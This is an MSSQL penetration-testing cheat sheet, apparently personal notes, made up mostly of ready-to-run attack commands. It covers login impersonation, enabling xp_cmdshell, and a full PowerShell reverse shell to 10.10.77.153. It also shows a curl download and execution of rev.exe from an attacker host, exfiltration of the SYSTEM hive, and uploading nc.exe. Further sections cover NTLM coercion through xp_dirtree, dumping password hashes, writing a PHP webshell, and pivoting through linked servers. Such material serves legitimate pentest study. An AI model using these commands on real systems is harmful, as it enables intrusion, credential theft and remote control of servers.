### Interact with mssql on windows 
```
sqlcmd -S 10.129.20.13 -U username -P Password123
```
### GUI Application with mssql on windows 
SQL Server Management Studio or SSMS
### MSSQL Default Database
```
Master
Model
Msdb
Tempdb
resource
```
### Queries to run 
```
# Get version
select @@version;
# Get user
SELECT SYSTEM_USER
# Verify if our current user has the sysadmin role
SELECT IS_SRVROLEMEMBER('sysadmin')

#show database 
SELECT name FROM master..sysdatabases;

# Use database
USE master

#Get table names
SELECT * FROM <databaseName>.INFORMATION_SCHEMA.TABLES;
SELECT * FROM information_schema.tables

# Get table content
> SELECT * FROM <database_name>.dbo.<table_name>

# Read file content
SELECT * FROM OPENROWSET(BULK N'C:\users\administrator\desktop\root.txt', SINGLE_CLOB) AS Contents
```
### If current user does not have permission o view database
Backgroup  
>SQL (HAERO\discovery  guest@master)> use hrappdb

>ERROR: Line 1: The server principal "HAERO\discovery" is not able to access the database "hrappdb" under the current security context.

Solution - find user which we can impersonate
```
SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE'
name             
--------------   
hrappdb-reader

SQL (HAERO\discovery  guest@master)> EXECUTE AS LOGIN = 'hrappdb-reader'
SQL (hrappdb-reader  guest@master)> use hrappdb
```
>Note: It's recommended to run EXECUTE AS LOGIN within the master DB, because all users, by default, have access to that database. If a user you are trying to impersonate doesn't have access to the DB you are connecting to it will present an error. Try to move to the master DB using USE master.
### Enable command execution
```
enable_xp_cmdshell;
```
```
EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

### Mssql Connection and Get Reverse Sehll
```
impacket-mssqlclient user:pass@IP
impacket-mssqlclient user:pass@IP -windows-auth

EXEC xp_cmdshell 'powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(''10.10.77.153'',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + ''PS '' + (pwd).Path + ''> '';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"'
```
Or 
```
EXECUTE xp_cmdshell 'curl http://192.168.45.202:8000/rev.exe -o C:\Users\Public\rev.exe';
EXECUTE xp_cmdshell 'c:\users\public\rev.exe';
rlwrap nc -nlvp 4444
```
### Sql authentication vs Windows authentication
>SQL Server Authentication:

>User Credentials: Requires a username and password specific to the SQL Server database.
Authentication Process: The SQL Server validates the username and password provided by the user.
Security Implications: Typically involves storing a username and password in the application's connection string. This method is more vulnerable to security threats if credentials are not adequately protected.
Example connection string using SQL Server Authentication:

>Windows Authentication:

>User Credentials: Relies on the user's Windows credentials (username and password) without requiring a separate SQL Server username and password.
Authentication Process: The SQL Server trusts the Windows authentication process, and the user is authenticated based on their Windows login credentials.
Security Implications: Generally considered more secure as it leverages the security features of the Windows operating system. Credentials are not typically stored in connection strings.

### MSSQL Upload and Download Files
```
proxychains4 -f /etc/proxychains4.conf crackmapexec(nxc) mssql 10.10.133.148 -u sql_svc -p Dolphin1 --get-file C:\\windows.old\\Windows\\System32\\SYSTEM /home/kali/Desktop/SYSTEM
proxychains4 -f /etc/proxychains4.conf crackmapexec(nxc) mssql 10.10.133.148 -u sql_svc -p Dolphin1 --put-file nc.exe C:\\Users\\Public\\nc.exe
```
### LLMNR/NBT-NS Poisoning through Mssql
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/0d89e7ee-4d0a-420b-854e-2ab67c7f3a9a)
```
EXEC xp_dirtree '\\10.10.14.31\share', 1, 1
Exec master.dbo.xp_dirtree '\\<attacker_IP>\any\thing'
EXEC master..xp_subdirs '\\<attacker_IP>\anything\'
EXEC master..xp_fileexist '\\<attacker_IP>\anything\'
```
### Get Hashed Pwd
```
SELECT * FROM master.sys.syslogins;
```
### Enable write file & write local file to achieve rce
```
sp_configure 'show advanced options', 1
GO
RECONFIGURE
GO
sp_configure 'Ole Automation Procedures', 1
GO
RECONFIGURE
GO

DECLARE @OLE INT
DECLARE @FileID INT
EXECUTE sp_OACreate 'Scripting.FileSystemObject', @OLE OUT
EXECUTE sp_OAMethod @OLE, 'OpenTextFile', @FileID OUT, 'c:\inetpub\wwwroot\webshell.php', 8, 1
EXECUTE sp_OAMethod @FileID, 'WriteLine', Null, '<?php echo shell_exec($_GET["c"]);?>'
EXECUTE sp_OADestroy @FileID
EXECUTE sp_OADestroy @OLE
GO
```
### read local file
```
SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents
GO
```
### Linked servers
>MSSQL has a configuration option called linked servers. Linked servers are typically configured to enable the database engine to execute a Transact-SQL statement that includes tables in another instance of SQL Server, or another database product such as Oracle.  

Identify linked server
```
SELECT srvname, isremote FROM sysservers
GO

srvname                             isremote
----------------------------------- --------
DESKTOP-MFERMN4\SQLEXPRESS          1
10.0.0.12\SQLEXPRESS                0
1 means is a remote server, and 0 is a linked server
```
Execute commands on linked server
```
EXECUTE('select @@servername, @@version, system_user, is_srvrolemember(''sysadmin'')') AT [10.0.0.12\SQLEXPRESS]
go
```
### MSSQL run python scripts
```
EXECUTE sp_execute_external_script @language = N'Python', @script = N'import sys print(sys.version)'
EXEC sp_configure 'external scripts enabled', 1;
RECONFIGURE
```
